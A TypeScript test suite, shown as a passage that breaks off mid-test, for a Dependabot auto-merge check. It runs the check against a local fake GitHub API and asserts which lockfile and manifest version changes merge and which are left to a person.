/**
 * The Dependabot auto-merge check through the package's bin dependabot-auto-merge, against a fake
 * GitHub API on this machine.
 *
 * Each case serves the answers GitHub would give, runs the file the bin names with node and asserts
 * the exit code, the line, the step output and the requests. The changed files follow a weekly
 * update of a workspace and a security update that changes the lockfile alone, cut to the
 * packages each case names.
 * Run with `pnpm test`, which runs the committed build in 'dist/'.
 */
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, beforeEach, describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { registryReadsOf, verdictOf } from '@honeyglass/actions/dependabot-auto-merge';
import type { RegistryFacts } from '@honeyglass/actions/dependabot-auto-merge';
import { readRefusal } from '@honeyglass/utils/ts';
import { stringify } from 'yaml';
import { z } from 'zod';

const ROOT = fileURLToPath(new URL('../../', import.meta.url));
const MANIFEST = z
  .object({ bin: z.object({ 'dependabot-auto-merge': z.string() }) })
  .parse(JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8')));
const BIN = join(ROOT, MANIFEST.bin['dependabot-auto-merge']);
const scratch = mkdtempSync(join(tmpdir(), 'dependabot-auto-merge.'));
after(() => rmSync(scratch, { recursive: true, force: true }));

const REPOSITORY = 'honeyglass/oriko';
const HEAD = 'a'.repeat(40);
const PARENT = 'c'.repeat(40);
const BRANCH = 'dependabot/npm_and_yarn/all-dependencies-66caca9684';
const DEPENDABOT = 'dependabot[bot]';
const COMMITS = `GET /repos/${REPOSITORY}/pulls/10/commits?per_page=100`;
const FILES = `GET /repos/${REPOSITORY}/pulls/10/files?per_page=100`;
const RULES = `GET /repos/${REPOSITORY}/rules/branches/main`;
const RULESETS = `/repos/${REPOSITORY}/rulesets`;
const RAW = 'application/vnd.github.raw+json';
// The request for a file's text at a commit.
const contents = (path: string, sha: string) =>
  `GET /repos/${REPOSITORY}/contents/${path}?ref=${sha}`;

// What the fake answers a request, by method and path, and every request it got. A list answers
// one entry per request, its last entry from then on, as a check run that finishes. An answer with
// raw is a file's text as the raw media type serves it.
type Answer = { status: number; body?: unknown; raw?: string | Buffer };
type Request = {
  key: string;
  authorization: string | undefined;
  accept: string | undefined;
  body: unknown;
};
const answers = new Map<string, Answer | Answer[]>();
const requests: Request[] = [];

const server = createServer((request, response) => {
  let text = '';
  request.on('data', (chunk: Buffer) => (text += chunk.toString()));
  request.on('end', () => {
    const key = `${request.method} ${request.url}`;
    const { authorization, accept } = request.headers;
    requests.push({ key, authorization, accept, body: text === '' ? undefined : JSON.parse(text) });
    const listed = answers.get(key) ?? { status: 404, body: { message: 'Not Found' } };
    const answer = Array.isArray(listed)
      ? listed.length > 1
        ? listed.shift()
        : listed[0]
      : listed;
    if (answer?.raw !== undefined) {
      response.writeHead(answer.status, { 'content-type': 'text/plain' });
      response.end(answer.raw);
      return;
    }
    response.writeHead(answer?.status ?? 500, { 'content-type': 'application/json' });
    response.end(JSON.stringify(answer?.body));
  });
});
let apiUrl = '';
before(async () => {
  await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve));
  apiUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});
after(() => server.close());

// A dependency as an importer records it, and an importer's dependencies by kind.
const locked = (specifier: string, version: string) => ({ specifier, version });
type Importer = Record<string, Record<string, ReturnType<typeof locked>>>;

// One lockfile document: its importers, then each key of packages with a hash of its own; `top`
// adds or replaces a top-level field.
const lockDocument = (
  packages: string[],
  importers: Record<string, Importer> = {},
  top: Record<string, unknown> = {},
) =>
  stringify({
    lockfileVersion: '9.0',
    settings: { autoInstallPeers: true, excludeLinksFromLockfile: false },
    importers,
    packages: Object.fromEntries(packages.map(key => [key, packageOf(key)])),
    ...top,
  });
const packageOf = (key: string, seed = key) => ({
  resolution: { integrity: `sha512-${createHash('sha512').update(seed).digest('base64')}` },
});

// A lockfile of the packages and the snapshots, each snapshot by its key and dependencies, beside
// the importers.
const snapped = (
  packages: string[],
  snapshots: Record<string, Record<string, string>>,
  importers: Record<string, Importer> = {},
) =>
  lockDocument(packages, importers, {
    snapshots: Object.fromEntries(
      Object.entries(snapshots).map(([key, dependencies]) => [key, { dependencies }]),
    ),
  });

// A weekly update of a workspace: a patch and a minor in the root package.json, a minor in a
// member's, each with its lockfile importer, beside a sub-dependency that stays.
const ROOT_MANIFEST = {
  name: 'oriko',
  private: true,
  scripts: { test: 'node --test' },
  dependencies: { zod: '4.6.5', yaml: '2.9.1' },
  devDependencies: { prettier: '3.9.10' },
};
const ROOT_HEAD = {
  ...ROOT_MANIFEST,
  dependencies: { zod: '4.6.7', yaml: '2.9.1' },
  devDependencies: { prettier: '3.10.2' },
};
const WEB_MANIFEST = { name: 'web', dependencies: { 'cross-spawn': '^7.0.6' } };
const ROOT_LOCK_BEFORE = lockDocument(
  ['cross-spawn@7.0.6', 'prettier@3.9.10', 'shebang-command@2.0.0', 'yaml@2.9.1', 'zod@4.6.5'],
  {
    '.': {
      dependencies: { zod: locked('4.6.5', '4.6.5'), yaml: locked('2.9.1', '2.9.1') },
      devDependencies: { prettier: locked('3.9.10', '3.9.10') },
    },
    'packages/web': { dependencies: { 'cross-spawn': locked('^7.0.6', '7.0.6') } },
  },
);
const ROOT_LOCK_AFTER = lockDocument(
  ['cross-spawn@7.1.2', 'prettier@3.10.2', 'shebang-command@2.0.0', 'yaml@2.9.1', 'zod@4.6.7'],
  {
    '.': {
      dependencies: { zod: locked('4.6.7', '4.6.7'), yaml: locked('2.9.1', '2.9.1') },
      devDependencies: { prettier: locked('3.10.2', '3.10.2') },
    },
    'packages/web': { dependencies: { 'cross-spawn': locked('^7.1.2', '7.1.2') } },
  },
);
const WEEKLY: Record<string, [string, string]> = {
  'package.json': [JSON.stringify(ROOT_MANIFEST), JSON.stringify(ROOT_HEAD)],
  'packages/web/package.json': [
    JSON.stringify(WEB_MANIFEST),
    JSON.stringify({ ...WEB_MANIFEST, dependencies: { 'cross-spawn': '^7.1.2' } }),
  ],
  'pnpm-lock.yaml': [ROOT_LOCK_BEFORE, ROOT_LOCK_AFTER],
};
const WEEKLY_MOVES =
  '"cross-spawn" 7.0.6 → 7.1.2 (minor), "prettier" 3.9.10 → 3.10.2 (minor), "zod" 4.6.5 → 4.6.7 (patch)';

// The changed files GitHub lists, each modified, and their texts at the parent and the head.
const serve = (files: Record<string, [string | Buffer, string | Buffer]>) => {
  const listed = Object.keys(files).map(filename => ({ filename, status: 'modified' }));
  answers.set(FILES, { status: 200, body: listed });
  for (const [path, [parent, head]] of Object.entries(files)) {
    answers.set(contents(path, PARENT), { status: 200, raw: parent });
    answers.set(contents(path, HEAD), { status: 200, raw: head });
  }
};

// A security update: the lockfile alone moves the versions, the manifests stay.
const lockOnly = (parent: string, head: string) => serve({ 'pnpm-lock.yaml': [parent, head] });

beforeEach(() => {
  answers.clear();
  requests.length = 0;
  serve(WEEKLY);
});

const commit = (
  fields: { sha?: string; author?: string | null; verified?: boolean; parents?: string[] } = {},
) => {
  const author = fields.author === undefined ? DEPENDABOT : fields.author;
  return {
    sha: fields.sha ?? HEAD,
    author: author === null ? null : { login: author },
    commit: { verification: { verified: fields.verified ?? true } },
    parents: (fields.parents ?? [PARENT]).map(sha => ({ sha })),
  };
};

const REQUIRED_CHECKS = [
  {
    type: 'required_status_checks',
    parameters: { required_status_checks: [{ context: 'checks (ubuntu-latest)' }] },
  },
  { type: 'update' },
];

// The event file of a pull request Dependabot opened against main, with the fields a case changes.
const eventFile = (pr: { author?: string; sender?: string; base?: string } = {}) => {
  const path = join(mkdtempSync(join(scratch, 'event.')), 'event.json');
  const event = {
    pull_request: {
      number: 10,
      user: { login: pr.author ?? DEPENDABOT },
      head: { sha: HEAD },
      base: { ref: pr.base ?? 'main' },
    },
    repository: { default_branch: 'main' },
    sender: { login: pr.sender ?? DEPENDABOT },
  };
  writeFileSync(path, JSON.stringify(event));
  return path;
};

type Run = { status: number | null; stdout: string; stderr: string; output: string };

// The bin with an environment of its own, so a CI runner's GITHUB_* reach no case.
const run = async (args: string[], env: Record<string, string> = {}): Promise<Run> => {
  const outputPath = join(mkdtempSync(join(scratch, 'output.')), 'output');
  writeFileSync(outputPath, '');
  const child = spawn(process.execPath, [BIN, ...args], {
    env: {
      PATH: process.env['PATH'] ?? '',
      GITHUB_API_URL: apiUrl,
      GITHUB_TOKEN: 'test-token',
      GITHUB_REPOSITORY: REPOSITORY,
      GITHUB_OUTPUT: outputPath,
      ...env,
    },
  });
  let stdout = '';
  let stderr = '';
  child.stdout.on('data', (chunk: Buffer) => (stdout += chunk.toString()));
  child.stderr.on('data', (chunk: Buffer) => (stderr += chunk.toString()));
  const status = await new Promise<number | null>(resolve => child.on('close', resolve));
  return { status, stdout, stderr, output: readFileSync(outputPath, 'utf8') };
};

// The kind and step of the refusal on stderr, the text between its stop-commands lines.
const refusalOf = (stderr: string) => {
  const found = readRefusal(stderr.split('\n').slice(1, -2).join('\n'));
  return found === undefined ? undefined : { kind: found.kind, step: found.step };
};
const STEP = 'dependabot auto-merge';

const check = (event = eventFile()) => run(['check'], { GITHUB_EVENT_PATH: event });

// The check on a verified Dependabot commit, asserted to merge with the line's text after its
// first colon.
const assertMergesLine = async (line: string) => {
  answers.set(COMMITS, { status: 200, body: [commit()] });
  answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
  const result = await check();
  assert.equal(result.status, 0, result.stderr);
  assert.equal(result.output, 'merge=true\n');
  assert.equal(result.stdout, `merge once the required checks pass: ${line}\n`);
};

// The same, with each update a minor or patch version, as the line names the moves.
const assertMerges = (moves: string) =>
  assertMergesLine(`each update is a minor or patch version: ${moves}`);

// The check on a verified Dependabot commit, asserted to leave it to the person for the reason.
const assertLeft = async (reason: RegExp, event = eventFile()) => {
  if (answers.has(COMMITS) === false) answers.set(COMMITS, { status: 200, body: [commit()] });
  const result = await check(event);
  assert.equal(result.status, 0, result.stderr);
  assert.equal(result.output, 'merge=false\n');
  assert.match(result.stdout, /^no merge, left to the person: /);
  assert.match(result.stdout, reason);
  assert.equal(
    requests.some(({ key }) => key === RULES),
    false,
  );
};

describe('check', () => {
  test('merges one verified Dependabot commit whose lockfile moves minor and patch versions', async () => {
    await assertMerges(WEEKLY_MOVES);
    const read = Object.keys(WEEKLY).flatMap(path => [
      [contents(path, PARENT), RAW],
      [contents(path, HEAD), RAW],
    ]);
    assert.deepEqual(
      requests.map(({ key, authorization, accept }) => [key, authorization, accept]),
      [
        [COMMITS, 'Bearer test-token', 'application/vnd.github+json'],
        [FILES, 'Bearer test-token', 'application/vnd.github+json'],
        ...read.map(([key, accept]) => [key, 'Bearer test-token', accept]),
        [RULES, 'Bearer test-token', 'application/vnd.github+json'],
      ],
    );
  });

  const left: [string, () => string, RegExp][] = [
    [
      'a push by another sender',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ sender: 'ssipahi' });
      },
      /its event was sent by ssipahi, not dependabot\[bot\]/,
    ],
    [
      'a changed workflow, as an update of a GitHub Action makes',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        answers.set(FILES, {
          status: 200,
          body: [{ filename: '.github/workflows/ci.yml', status: 'modified' }],
        });
        return eventFile();
      },
      /".github\/workflows\/ci.yml" is "modified", and only a modified package.json or pnpm-lock.yaml merges/,
    ],
    [
      'an added manifest',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        answers.set(FILES, { status: 200, body: [{ filename: 'package.json', status: 'added' }] });
        return eventFile();
      },
      /"package.json" is "added"/,
    ],
    [
      'a full page of changed files, which may hold more',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        const files = Array.from({ length: 100 }, (_, at) => ({
          filename: `packages/p${at}/package.json`,
          status: 'modified',
        }));
        answers.set(FILES, { status: 200, body: files });
        return eventFile();
      },
      /GitHub listed 100 changed files, and only 1 to 99 merge/,
    ],
    [
      'a second commit',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit(), commit({ author: 'ssipahi' })] });
        return eventFile();
      },
      /holds 2 commits/,
    ],
    [
      'an unverified commit',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit({ verified: false })] });
        return eventFile();
      },
      /did not verify/,
    ],
    [
      'a commit by another author',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit({ author: null })] });
        return eventFile();
      },
      /is by "no GitHub user"/,
    ],
    [
      'a commit other than the head',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit({ sha: 'b'.repeat(40) })] });
        return eventFile();
      },
      /not the head commit/,
    ],
    [
      'a pull request by another author',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ author: 'ssipahi' });
      },
      /opened by ssipahi, not dependabot\[bot\]/,
    ],
    [
      'a pull request against another branch',
      () => {
        answers.set(COMMITS, { status: 200, body: [commit()] });
        return eventFile({ base: 'release' });
      },
      /targets release, not the default branch main/,
    ],
  ];
  for (const [name, arrange, reason] of left) {
    test(`leaves ${name} to the person, and reads no file`, async () => {
      await assertLeft(reason, arrange());
      assert.equal(
        requests.some(({ key }) => key.includes('/contents/')),
        false,
      );
    });
  }

  test("leaves a person's lockfile change to the person while the contents API fails", async () => {
    answers.set(COMMITS, { status: 200, body: [commit({ author: 'ssipahi' })] });
    lockOnly(lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4']));
    for (const sha of [PARENT, HEAD])
      answers.set(contents('pnpm-lock.yaml', sha), { status: 500, raw: 'Server Error' });
    await assertLeft(/opened by ssipahi, not dependabot\[bot\]/, eventFile({ author: 'ssipahi' }));
    assert.equal(
      requests.some(({ key }) => key.includes('/contents/')),
      false,
    );
  });

  test('leaves a commit with no parent or with two to the person, and reads no file', async () => {
    for (const parents of [[], [PARENT, 'd'.repeat(40)]]) {
      requests.length = 0;
      answers.set(COMMITS, { status: 200, body: [commit({ parents })] });
      await assertLeft(new RegExp(`its commit has ${parents.length} parents`));
      assert.equal(
        requests.some(({ key }) => key.includes('/contents/')),
        false,
      );
    }
  });

  test('leaves a path that does not stay as it is below the contents URL unread', async () => {
    for (const path of ['packages/./web/package.json', '../package.json']) {
      requests.length = 0;
      answers.set(FILES, { status: 200, body: [{ filename: path, status: 'modified' }] });
      await assertLeft(/the check holds no text of /);
      assert.equal(
        requests.some(({ key }) => key.includes('/contents/')),
        false,
      );
    }
  });

  test('refuses a merge on a default branch that requires no check', async () => {
    answers.set(COMMITS, { status: 200, body: [commit()] });
    answers.set(RULES, { status: 200, body: [{ type: 'update' }] });
    const result = await check();
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
  });

  test("refuses when GitHub's API refuses the request", async () => {
    const result = await check();
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
  });

  // Each answer made only when its case runs, as one holds more than 100 MiB.
  const unreadable: [string, () => Answer, string, RegExp][] = [
    [
      'refuses a lockfile the contents API refuses',
      () => ({ status: 404, raw: 'Not Found' }),
      'ask',
      /GitHub answered 404 to GET /,
    ],
    [
      'asks for a re-run when the contents API fails',
      () => ({ status: 502, raw: 'Bad Gateway' }),
      'retry',
      /GitHub answered 502 to GET /,
    ],
    [
      'asks for a re-run when the contents API answers a conflict',
      () => ({ status: 409, raw: 'Conflict' }),
      'retry',
      /GitHub answered 409 to GET /,
    ],
    [
      'refuses a text that is no UTF-8',
      () => ({ status: 200, raw: Buffer.from([0x6c, 0xff, 0xfe]) }),
      'ask',
      /answered no UTF-8 text/,
    ],
    [
      'refuses a text larger than GitHub serves',
      () => ({ status: 200, raw: Buffer.alloc(100 * 1024 * 1024 + 1, 0x61) }),
      'ask',
      /answered more than 104857600 bytes/,
    ],
  ];
  for (const [name, answer, kind, reason] of unreadable) {
    test(name, async () => {
      answers.set(COMMITS, { status: 200, body: [commit()] });
      answers.set(contents('pnpm-lock.yaml', HEAD), answer());
      const result = await check();
      assert.equal(result.status, 2);
      assert.equal(result.output, '');
      assert.deepEqual(refusalOf(result.stderr), { kind, step: STEP });
      assert.match(result.stderr, reason);
    });
  }

  test('reads a text of exactly the largest size GitHub serves', async () => {
    const head = Buffer.alloc(100 * 1024 * 1024, 0x20);
    head.write(lockDocument(['foo@1.2.4']));
    lockOnly(lockDocument(['foo@1.2.3']), head.toString());
    await assertMerges('"foo" 1.2.3 → 1.2.4 (patch)');
  });

  test('refuses an API URL that would send the token elsewhere', async () => {
    const result = await run(['check'], {
      GITHUB_EVENT_PATH: eventFile(),
      GITHUB_API_URL: 'https://example.com',
    });
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'ask', step: STEP });
    assert.deepEqual(requests, []);
  });

  test('refuses to run outside a pull request job', async () => {
    const result = await run(['check']);
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
  });
});

describe('check, the versions a lockfile moves', () => {
  const merged: [string, string[], string[], string][] = [
    [
      'a sub-dependency a security update moves',
      ['cross-spawn@7.0.6'],
      ['cross-spawn@7.1.2'],
      '"cross-spawn" 7.0.6 → 7.1.2 (minor)',
    ],
    [
      'each version on its own, from the highest below it',
      ['cross-spawn@6.0.5', 'cross-spawn@7.0.6'],
      ['cross-spawn@6.0.6', 'cross-spawn@7.1.2'],
      '"cross-spawn" 6.0.5 → 6.0.6 (patch), "cross-spawn" 7.0.6 → 7.1.2 (minor)',
    ],
    ['a patch of a 0.x version', ['foo@0.3.1'], ['foo@0.3.2'], '"foo" 0.3.1 → 0.3.2 (patch)'],
    [
      'a scoped package',
      ['@types/node@24.19.2'],
      ['@types/node@24.19.4'],
      '"@types/node" 24.19.2 → 24.19.4 (patch)',
    ],
    [
      'the next prerelease of a prerelease that no importer depends on',
      ['foo@1.2.3-rc.1'],
      ['foo@1.2.3-rc.2'],
      '"foo" 1.2.3-rc.1 → 1.2.3-rc.2 (patch)',
    ],
  ];
  for (const [name, parent, head, moves] of merged) {
    test(`merges ${name}`, async () => {
      lockOnly(lockDocument(parent), lockDocument(head));
      await assertMerges(moves);
    });
  }

  const waits: [string, string[], string[], RegExp][] = [
    [
      'a major version beside the one that stays',
      ['cross-spawn@7.0.6'],
      ['cross-spawn@7.0.6', 'cross-spawn@8.0.0'],
      /"cross-spawn" 7.0.6 → 8.0.0 is "version-update:semver-major"/,
    ],
    [
      'a 0.x minor',
      ['foo@0.3.1'],
      ['foo@0.4.0'],
      /"foo" 0.3.1 → 0.4.0 is "version-update:semver-major"/,
    ],
    [
      'a 0.0.x patch',
      ['foo@0.0.3'],
      ['foo@0.0.4'],
      /"foo" 0.0.3 → 0.0.4 is "version-update:semver-major"/,
    ],
    [
      'a prerelease above a release',
      ['foo@1.2.3'],
      ['foo@1.3.0-rc.1'],
      /"foo" 1.2.3 → 1.3.0-rc.1 is "version-update:semver-major"/,
    ],
    [
      'a prerelease of the next patch',
      ['foo@1.2.3'],
      ['foo@1.2.4-0'],
      /"foo" 1.2.3 → 1.2.4-0 is "version-update:semver-major"/,
    ],
    [
      'a version that moves down',
      ['foo@1.2.3'],
      ['foo@1.2.2'],
      /"foo@1.2.2" moves down in "pnpm-lock.yaml"/,
    ],
    ['a release below its prerelease', ['foo@1.2.3-rc.1'], ['foo@1.2.2'], /"foo@1.2.2" moves down/],
    [
      'a package new to the lockfile',
      ['foo@1.2.3'],
      ['foo@1.2.3', 'bar@1.0.0'],
      /"bar" is new in "pnpm-lock.yaml"/,
    ],
    [
      'a version the parent holds with a build written beside it',
      ['foo@1.0.0', 'foo@1.2.3'],
      ['foo@1.0.0', 'foo@1.2.3+build.1'],
      /"foo@1.2.3\+build.1" is a version the parent holds, written another way/,
    ],
    [
      'a version the parent holds with a leading zero',
      ['foo@1.0.0', 'foo@1.2.3'],
      ['foo@1.0.0', 'foo@01.2.3'],
      /"foo@01.2.3" is a version the parent holds, written another way/,
    ],
    [
      'a key with a peer suffix, which does not split by the grammar',
      ['foo@1.2.3'],
      ['foo@1.2.4(bar@1.0.0)'],
      /"foo@1.2.4\(bar@1.0.0\)" is no registry version/,
    ],
    [
      'a GitHub dependency that moves to another commit',
      [`@honeyglass/utils@https://codeload.github.com/honeyglass/utils/tar.gz/${'1'.repeat(40)}`],
      [`@honeyglass/utils@https://codeload.github.com/honeyglass/utils/tar.gz/${'2'.repeat(40)}`],
      /"@honeyglass\/utils@https:\/\/codeload.github.com\/honeyglass\/utils\/tar.gz\/2{40}" is no registry version/,
    ],
    [
      'a lockfile that moves no version',
      ['foo@1.2.3'],
      ['foo@1.2.3'],
      /"pnpm-lock.yaml" moves no version/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(lockDocument(parent), lockDocument(head));
      await assertLeft(reason);
    });
  }

  test('leaves a version kept with another resolution to the person', async () => {
    const { resolution } = packageOf('foo@1.2.3');
    const tarball = 'https://registry.npmjs.org/foo/-/foo-1.2.3.tgz';
    for (const kept of [
      packageOf('foo@1.2.3', 'other'),
      { resolution: { ...resolution, tarball } },
    ]) {
      const other = stringify({
        lockfileVersion: '9.0',
        settings: { autoInstallPeers: true, excludeLinksFromLockfile: false },
        packages: { 'foo@1.2.3': kept, 'bar@1.0.1': packageOf('bar@1.0.1') },
      });
      lockOnly(lockDocument(['foo@1.2.3', 'bar@1.0.0']), other);
      await assertLeft(/"foo@1.2.3" in "pnpm-lock.yaml" keeps its version with another resolution/);
    }
  });

  test('leaves a lockfile whose text changes but no version or dependency moves to the person', async () => {
    const importers = { '.': { dependencies: { foo: locked('1.2.3', '1.2.3') } } };
    const head = stringify({
      packages: { 'foo@1.2.3': packageOf('foo@1.2.3') },
      importers,
      settings: { autoInstallPeers: true, excludeLinksFromLockfile: false },
      lockfileVersion: '9.0',
    });
    lockOnly(lockDocument(['foo@1.2.3'], importers), `# reordered\n${head}`);
    await assertLeft(/"pnpm-lock.yaml" moves no version/);
  });

  const unsettled: [string, Record<string, unknown>, RegExp][] = [
    ['lockfileVersion', { lockfileVersion: '6.0' }, /no lockfile of the form the supply check/],
    ['settings', { settings: { autoInstallPeers: true } }, /changes its lockfileVersion, settings/],
    [
      'catalogs',
      { catalogs: { default: { zod: locked('4.6.7', '4.6.7') } } },
      /changes its lockfileVersion, settings or catalogs/,
    ],
  ];
  for (const [field, top, reason] of unsettled) {
    test(`leaves a lockfile whose ${field} changes beside its versions to the person`, async () => {
      lockOnly(lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'], {}, top));
      await assertLeft(reason);
    });
  }

  test('leaves a lockfile that is no YAML, or no lockfile, to the person', async () => {
    for (const [head, reason] of [
      ['packages: [', /"pnpm-lock.yaml": YAML with an error/],
      ['packages: {}\nlockfileVersion: 9\n', /no lockfile of the form the supply check allows/],
      ['', /0 YAML documents/],
    ] as const) {
      lockOnly(lockDocument(['foo@1.2.3']), head);
      await assertLeft(reason);
    }
  });

  // pnpm's own document first, as pnpm writes it with packageManager set, then the project's.
  const twoDocuments = (pnpm: string, packages: string[]) =>
    [
      '---',
      lockDocument([`pnpm@${pnpm}`], {
        '.': { packageManagerDependencies: { pnpm: locked(pnpm, pnpm) } },
      }),
      '---',
      lockDocument(packages),
    ].join('\n');

  test('merges a lockfile of two documents, each judged against its own', async () => {
    lockOnly(twoDocuments('12.9.0', ['foo@1.2.3']), twoDocuments('12.9.0', ['foo@1.2.4']));
    await assertMerges('"foo" 1.2.3 → 1.2.4 (patch)');
  });

  test('leaves a major version in the first of two documents to the person', async () => {
    lockOnly(twoDocuments('12.9.0', ['foo@1.2.3']), twoDocuments('13.0.0', ['foo@1.2.4']));
    await assertLeft(/"pnpm" 12.9.0 → 13.0.0 is "version-update:semver-major"/);
  });

  test('leaves a lockfile whose number of documents changes to the person', async () => {
    lockOnly(lockDocument(['foo@1.2.3']), twoDocuments('12.9.0', ['foo@1.2.4']));
    await assertLeft(/holds 2 YAML documents, and 1 at the parent/);
  });

  test('judges each lockfile of a workspace on its own', async () => {
    serve({
      'pnpm-lock.yaml': [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])],
      'tools/pnpm-lock.yaml': [lockDocument(['foo@2.0.0']), lockDocument(['foo@2.1.0'])],
    });
    await assertMerges('"foo" 1.2.3 → 1.2.4 (patch), "foo" 2.0.0 → 2.1.0 (minor)');
  });

  test('leaves a major version in a second lockfile to the person', async () => {
    serve({
      'pnpm-lock.yaml': [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])],
      'tools/pnpm-lock.yaml': [lockDocument(['foo@1.2.3']), lockDocument(['foo@2.0.0'])],
    });
    await assertLeft(/"foo" 1.2.3 → 2.0.0 is "version-update:semver-major"/);
  });
});

describe('check, the dependencies an importer moves', () => {
  // A lockfile whose root importer resolves foo to `version`, beside the packages it holds.
  const direct = (version: string, packages: string[], specifier = version) =>
    lockDocument(packages, { '.': { dependencies: { foo: locked(specifier, version) } } });

  test('merges a direct minor while another major of the package is held', async () => {
    lockOnly(
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0']),
      direct('1.1.0', ['foo@1.1.0', 'foo@2.0.0']),
    );
    await assertMerges('"foo" 1.0.0 → 1.1.0 (minor)');
  });

  test('merges a dependency whose peer suffix alone changes', async () => {
    const lock = (peer: string) =>
      lockDocument([`eslint@${peer}`, 'typescript-eslint@8.71.0'], {
        '.': {
          devDependencies: {
            eslint: locked(peer, peer),
            'typescript-eslint': locked('8.71.0', `8.71.0(eslint@${peer})`),
          },
        },
      });
    lockOnly(lock('10.12.0'), lock('10.13.0'));
    await assertMerges('"eslint" 10.12.0 → 10.13.0 (minor)');
  });

  const waits: [string, string, string, RegExp][] = [
    [
      'a direct major judged from its own version, not from a lower one of that major',
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0']),
      direct('2.1.0', ['foo@2.0.0', 'foo@2.1.0']),
      /"foo" 1.0.0 → 2.1.0 is "version-update:semver-major"/,
    ],
    [
      'a direct major to a version the lockfile already holds',
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0']),
      direct('2.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1']),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a direct move down to a version the lockfile already holds',
      direct('2.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0']),
      direct('1.0.0', ['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1']),
      /"foo" 2.0.0 → 1.0.0 moves down in the importer "\." of "pnpm-lock.yaml"/,
    ],
    [
      'a workspace member that moves to a major the lockfile already holds',
      lockDocument(['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.0'], {
        'packages/x': { devDependencies: { foo: locked('*', '1.0.0') } },
      }),
      lockDocument(['foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1'], {
        'packages/x': { devDependencies: { foo: locked('*', '2.0.0') } },
      }),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a switch to an npm: alias of another package',
      direct('1.0.0', ['foo@1.0.0', 'bar@2.0.0']),
      direct('bar@2.1.0', ['bar@2.0.0', 'bar@2.1.0'], 'npm:bar@^2.1.0'),
      /"foo" 1.0.0 → bar@2.1.0 is no move between registry versions/,
    ],
    [
      'a switch to a link',
      direct('1.0.0', ['foo@1.0.0', 'bar@1.0.0']),
      direct('link:../foo', ['foo@1.0.0', 'bar@1.0.1'], 'link:../foo'),
      /"foo" 1.0.0 → link:..\/foo is no move between registry versions/,
    ],
    [
      'an importer that starts to use a package the lockfile holds',
      lockDocument(['foo@1.0.0', 'bar@1.0.0']),
      direct('1.0.0', ['foo@1.0.0', 'bar@1.0.1']),
      /the importer "\." of "pnpm-lock.yaml" starts to use "foo"/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(parent, head);
      await assertLeft(reason);
    });
  }
});

describe('check, the dependencies a snapshot moves', () => {
  const STAGED = ['lint-staged@17.6.2', 'listr2@9.0.1', 'string-argv@0.3.2'];

  test('merges a package whose dependencies stay or move a patch', async () => {
    lockOnly(
      snapped(STAGED, { 'lint-staged@17.6.2': { listr2: '9.0.1', 'string-argv': '0.3.2' } }),
      snapped(['lint-staged@17.6.3', 'listr2@9.0.2', 'string-argv@0.3.2'], {
        'lint-staged@17.6.3': { listr2: '9.0.2', 'string-argv': '0.3.2' },
      }),
    );
    await assertMerges('"lint-staged" 17.6.2 → 17.6.3 (patch), "listr2" 9.0.1 → 9.0.2 (patch)');
  });

  test('merges a dependency judged against any snapshot of the version it moves from', async () => {
    lockOnly(
      snapped(['foo@1.0.0', 'bar@1.0.0', 'bar@2.0.0', 'peer@1.0.0', 'peer@2.0.0'], {
        'foo@1.0.0(peer@1.0.0)': { bar: '1.0.0' },
        'foo@1.0.0(peer@2.0.0)': { bar: '2.0.0' },
      }),
      snapped(['foo@1.0.1', 'bar@1.0.0', 'bar@2.0.0', 'peer@1.0.0', 'peer@2.0.0'], {
        'foo@1.0.1(peer@2.0.0)': { bar: '2.0.0' },
      }),
    );
    await assertMerges('"foo" 1.0.0 → 1.0.1 (patch)');
  });

  test('merges a package whose patch moves its dependency a 0.x minor, naming the step', async () => {
    lockOnly(
      snapped(STAGED, { 'lint-staged@17.6.2': { listr2: '9.0.1', 'string-argv': '0.3.2' } }),
      snapped(['lint-staged@17.6.3', 'listr2@9.0.1', 'string-argv@0.4.0'], {
